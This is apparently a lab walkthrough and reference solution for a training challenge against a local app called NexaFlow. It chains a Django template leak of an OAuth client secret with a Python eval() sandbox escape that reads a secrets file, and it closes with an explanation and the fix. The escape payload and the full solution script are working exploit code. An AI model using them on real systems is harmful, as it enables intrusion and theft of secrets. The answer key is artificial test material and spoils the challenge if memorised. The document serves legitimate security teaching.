# Walkthrough: Partner pricing (REST-INS-01)

**Engines:** Django templates 5.2.19, then Python `eval()` on Python 3.12 (worker `api-ins-pricing`) ·
**Account:** `elena.rossi` (marketing) · **API:** REST v2, `http://127.0.0.1:8580/api/v2`

The chain has four steps. Each one needs what the one before it gave:

| Step | Where | What | Technique |
|---|---|---|---|
| 1 | page | the portal's welcome message preview gives away the portal application's client secret | context |
| 2 | REST | the client credentials grant turns it into a partner access token | feature |
| 3 | REST | the partner API document, served only to partner tokens, lists the quote simulation | feature |
| 4 | REST | the simulation evaluates the partner's discount formula with `eval()` | expression |

## 1. The partner portal (page)

Sign in to NexaFlow as `elena.rossi`. Marketing has a page the other roles do not: **Partner portal**
(`/partner-portal`). It previews the welcome message partners see, and its **Portal application** card shows the
client the portal signs in with: client ID `kr-partner-portal`, client secret *never displayed*, token endpoint
`POST /api/v2/oauth/token`, scope `partner.quotes`, and the partner API at `/api/v2/partner`. The help lists
`{{ portal.name }}`, `{{ portal.oauth.client_id }}` and `{{ portal.oauth.token_url }}`.

The preview is a Django template. Preview what the objects are:

```
{{ portal }} / {{ portal.oauth }} / {{ portal.oauth.token_url }}
```

```
Kestrel Ridge Partner Portal / OAuth client kr-partner-portal / /api/v2/oauth/token
```

`portal.oauth` is the portal's OAuth client object, not a dictionary of the three values the help lists. Django
resolves any attribute it has:

```
{{ portal.oauth.client_secret }}
```

```
43fe5bbf1744a73e350546e8
```

The secret changes on every reset.

## 2. A partner access token (REST)

The partner API says how partners authenticate:

```bash
curl -s http://127.0.0.1:8580/api/v2/partner
# {"authentication":"OAuth 2.0 client credentials: POST /api/v2/oauth/token, then Authorization: Bearer <access_token>","documentation":"/api/v2/partner/openapi.json (partner access token required)","name":"NexaFlow partner API","version":"2.6"}

curl -s http://127.0.0.1:8580/api/v2/oauth/token -d grant_type=client_credentials -d client_id=kr-partner-portal \
  -d client_secret=43fe5bbf1744a73e350546e8
# {"access_token":"nfp_cf5f392c0fd534a493c5d0a1f34bd912","expires_in":3600,"scope":"partner.quotes","token_type":"Bearer"}
```

An API key is not enough for partner endpoints:

```bash
curl -s http://127.0.0.1:8580/api/v2/partner/openapi.json -H "X-API-Key: <elena's key>"
# {"error":{"code":"partner_token_required","message":"Partner endpoints accept a partner access token (OAuth 2.0 client credentials, POST /api/v2/oauth/token), not an API key."}}
```

## 3. The partner API document (REST)

```bash
export TOKEN=nfp_cf5f392c0fd534a493c5d0a1f34bd912
curl -s http://127.0.0.1:8580/api/v2/partner/openapi.json -H "Authorization: Bearer $TOKEN" | \
  jq -c '{paths: (.paths|keys), formula: .paths["/quotes:simulate"].post.requestBody.content["application/json"].schema.properties.discount_formula.description}'
```

```json
{"paths":["/products","/quotes:simulate"],"formula":"The partner's discount agreement as a pricing formula. Names: subtotal, quantity, customer.segment, customer.region, customer.years; functions min, max, round, abs; x if condition else y. Without a formula the partner's standard 4 % applies."}
```

None of this is in `/api/openapi.json`; only partner tokens see it.

## 4. The discount formula (REST)

```bash
q() { curl -s http://127.0.0.1:8580/api/v2/partner/quotes:simulate -H "Authorization: Bearer $TOKEN" \
        -H "Content-Type: application/json" \
        -d "$(jq -n --arg f "$1" '{customer:"KRD-10053", lines:[{sku:"KR-1001", quantity:120}], discount_formula:$f}')"; echo; }
q "subtotal * 0.06 if quantity >= 100 else subtotal * 0.04"
# {"currency":"GBP","customer":"KRD-10053","discount":102.24,"quantity":120,"subtotal":1704.0,"total":1601.76}
q "open('/etc/hostname')"
# {"error":{"code":"invalid_formula","message":"Formula error: NameError: name 'open' is not defined"}}
q "().__class__.__base__"
# {"currency":"GBP","customer":"KRD-10053","discount":"<class 'object'>","quantity":120,"subtotal":1704.0,"warnings":["The discount formula did not return an amount."]}
```

A `NameError` and a Python class in the discount: the formula is Python, evaluated with no builtins, and a value
that is not a number comes back as its `repr`. The object graph is still there: every class of the process is a
subclass of `object`, and `warnings.catch_warnings` keeps a reference to the `warnings` module, whose builtins are
complete.

```bash
q "[c.__name__ for c in ().__class__.__base__.__subclasses__() if 'warn' in c.__name__]"
# {…,"discount":"['catch_warnings', 'warn_about_renamed_method']",…}
q "[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == 'catch_warnings'][0]()._module.__builtins__['open']('/srv/worker/secrets/node-token').read()"
```

```json
{"currency":"GBP","customer":"KRD-10053","discount":"'80d5a607cfc14d260a07a33ccfa0c42a'","quantity":120,"subtotal":1704.0,"warnings":["The discount formula did not return an amount."]}
```

The discount is the 32-hex node token of the pricing service, and the lab page reports *The rendering node's
private token was read and returned by quote.simulate*.

## 5. Why it works

Two injection points in one service, joined by ordinary features:

- `vulnerable_welcome()` renders marketing's message with Django and a `PartnerPortal` object whose `oauth`
  attribute is the live `OAuthClient`, secret included. Django templates cannot run code, but they print any
  attribute of what they are given.
- `vulnerable_simulate()` checks the partner token and runs `eval(formula, {"__builtins__": {}, min, max, round,
  abs}, names)`. Empty builtins are not a sandbox: attribute access reaches the class hierarchy and, from there,
  a module that still has `open`.

The OAuth grant and the token-only document are not vulnerabilities; they only hand the next step on.

## 6. The fix

On the patched build the preview prints the client ID and nothing for the secret:

```
[{{ portal.oauth.client_id }}] [{{ portal.oauth.client_secret }}]   →   [kr-partner-portal] []
```

`secure_welcome()` passes plain values (the portal's public details and its client ID and token URL), never the
OAuth client. `secure_simulate()` parses the formula and interprets an allow-listed AST (names, numbers, arithmetic,
comparisons, `x if c else y`, `min`, `max`, `round`, `abs`): with a known secret, the standard formula still prices
the quote (`discount 102.24`), and the escape formula is refused with `The formula is not valid: unsupported
expression.`

## 7. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```
[0] signed in as elena.rossi (marketing): Partner portal
[1] 'Hello Northgate Building Supplies: Kestrel Ridge Partner Portal / OAuth client kr-partner-portal'
    {{ portal.oauth.client_secret }} -> 921d1ba2c52397c89b98b552
[2] POST /api/v2/oauth/token -> Bearer nfp_90cbf7636ccddb2870668bfec230f617 (scope partner.quotes)
[3] partner OpenAPI: POST /api/v2/partner/quotes:simulate; discount_formula: The partner's discount agreement as a pricing formula. Names: subtotal, quantity, customer.segment, customer.region, customer.years; functions min, max, round, abs; x if condition else y. Without a formula the partner's standard 4 % applies.
[4] standard formula: 200 {'currency': 'GBP', 'customer': 'KRD-10053', 'discount': 102.24, 'quantity': 120, 'subtotal': 1704.0, 'total': 1601.76}
    ().__class__.__base__: 200 {'currency': 'GBP', 'customer': 'KRD-10053', 'discount': "<class 'object'>", 'quantity': 120, 'subtotal': 1704.0, 'warnings': ['The discount formula did not return an amount.']}
    escape formula: discount = '033da936a28803b7e8f264de86a7426d'
OBJECTIVE: node token of api-ins-pricing: 033da936a28803b7e8f264de86a7426d
```

On the patched build it stops with `BLOCKED at step 1: the welcome message does not reach the portal's OAuth client
('')` and exits with status 1; with a secret taken from the vulnerable build, it stops at step 4.

The full script (`solution.py`, Python 3 standard library only):

```python
#!/usr/bin/env python3
"""REST-INS-01 Partner pricing: portal branding to quote simulation. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
  1. page   Marketing's Partner portal page previews the portal's welcome message (Django templates) with the
            portal object, which also holds its OAuth client: {{ portal.oauth.client_secret }}       (context)
  2. REST   POST /api/v2/oauth/token with the client credentials grant gives a partner access token  (feature)
  3. REST   /api/v2/partner/openapi.json, served only to partner tokens, lists POST quotes:simulate   (feature)
  4. REST   quotes:simulate evaluates the partner's discount formula with Python eval() and empty
            builtins; the object graph still leads to open() and the node token                    (expression)
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 1, and at step 4 when the client secret is already known).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

TOKEN_FILE = "/srv/worker/secrets/node-token"
QUOTE = {"customer": "KRD-10053", "lines": [{"sku": "KR-1001", "quantity": 120}]}
# No builtins in the formula's globals, but every object knows its class: object.__subclasses__() lists
# warnings.catch_warnings, whose instances keep a reference to the warnings module and its builtins.
ESCAPE = ("[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == 'catch_warnings'][0]()"
          f"._module.__builtins__['open']('{TOKEN_FILE}').read()")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        return json.loads(self.text) if self.text else None


def http_request(method: str, url: str, body=None, headers: dict | None = None,
                 content_type: str = "application/json") -> Response:
    hdrs = dict(headers or {})
    data = None
    if body is not None:
        if isinstance(body, dict) and content_type == "application/x-www-form-urlencoded":
            data = urllib.parse.urlencode(body).encode()
        else:
            data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
        hdrs["Content-Type"] = content_type
    req = urllib.request.Request(url, data=data, method=method, headers=hdrs)
    try:
        with urllib.request.urlopen(req, timeout=60) as resp:
            return Response(resp.status, resp.headers, resp.read().decode())
    except urllib.error.HTTPError as err:
        return Response(err.code, err.headers, err.read().decode())


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.app = app.rstrip("/")
        self.browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.browser.open(self.app + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict, csrf_from: str | None = None) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(csrf_from or path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.browser.open(self.app + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()


def preview(nf: NexaFlow, template: str) -> str:
    """The welcome message as the Partner portal page previews it (the srcdoc of its preview frame)."""
    status, page = nf.post_form("/partner-portal/preview", {"welcome_template": template}, csrf_from="/partner-portal")
    frame = re.search(r'<iframe class="doc-frame[^"]*"[^>]*\ssrcdoc="([^"]*)"', page)
    if status != 200 or not frame:
        error = re.search(r'<div class="alert alert-error"[^>]*>(.*?)</div>', page, re.S)
        raise Blocked(f"step 1: the preview failed ({status}: {html.unescape(error.group(1)) if error else ''})")
    return html.unescape(frame.group(1))


def step1_client_secret(nf: NexaFlow) -> str:
    print(f"[1] {preview(nf, 'Hello {{ partner.company }}: {{ portal.name }} / {{ portal.oauth }}')!r}")
    secret = preview(nf, "{{ portal.oauth.client_secret }}").strip()
    if not re.fullmatch(r"[0-9a-f]{24}", secret):
        raise Blocked(f"step 1: the welcome message does not reach the portal's OAuth client ({secret!r})")
    print(f"    {{{{ portal.oauth.client_secret }}}} -> {secret}")
    return secret


def step2_access_token(app: str, secret: str) -> str:
    r = http_request("POST", f"{app}/api/v2/oauth/token",
                     {"grant_type": "client_credentials", "client_id": "kr-partner-portal", "client_secret": secret},
                     content_type="application/x-www-form-urlencoded")
    if r.status != 200:
        raise Blocked(f"step 2: no access token ({r.status}: {r.text[:200]})")
    token = r.json()["access_token"]
    print(f"[2] POST /api/v2/oauth/token -> {r.json()['token_type']} {token} (scope {r.json()['scope']})")
    return token


def step3_partner_document(app: str, token: str) -> str:
    r = http_request("GET", f"{app}/api/v2/partner/openapi.json", headers={"Authorization": f"Bearer {token}"})
    if r.status != 200:
        raise Blocked(f"step 3: the partner document is not served ({r.status}: {r.text[:200]})")
    doc = r.json()
    path = next(p for p in doc["paths"] if p.endswith(":simulate"))
    formula = doc["paths"][path]["post"]["requestBody"]["content"]["application/json"]["schema"]["properties"][
        "discount_formula"]
    print(f"[3] partner OpenAPI: POST {doc['servers'][0]['url']}{path}; discount_formula: {formula['description']}")
    return doc["servers"][0]["url"] + path


def simulate(app: str, token: str, path: str, formula: str) -> Response:
    return http_request("POST", app + path, {**QUOTE, "discount_formula": formula},
                        headers={"Authorization": f"Bearer {token}"})


def step4_node_token(app: str, token: str, path: str) -> str:
    legit = simulate(app, token, path, "subtotal * 0.06 if quantity >= 100 else subtotal * 0.04")
    print(f"[4] standard formula: {legit.status} {legit.json()}")
    probe = simulate(app, token, path, "().__class__.__base__")
    print(f"    ().__class__.__base__: {probe.status} {probe.json()}")
    r = simulate(app, token, path, ESCAPE)
    match = re.search(r"\b[0-9a-f]{32}\b", str((r.json() or {}).get("discount", ""))) if r.status == 200 else None
    if not match:
        raise Blocked(f"step 4: the formula did not read the file ({r.status}: {r.text[:200]})")
    print(f"    escape formula: discount = {r.json()['discount']}")
    return match.group(0)


def solve(args) -> str:
    app = args.app.rstrip("/")
    nf = NexaFlow(app, args.user, args.password)
    print(f"[0] signed in as {args.user} (marketing): Partner portal")
    secret = step1_client_secret(nf)
    token = step2_access_token(app, secret)
    path = step3_partner_document(app, token)
    return step4_node_token(app, token, path)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="elena.rossi")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: node token of api-ins-pricing: {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
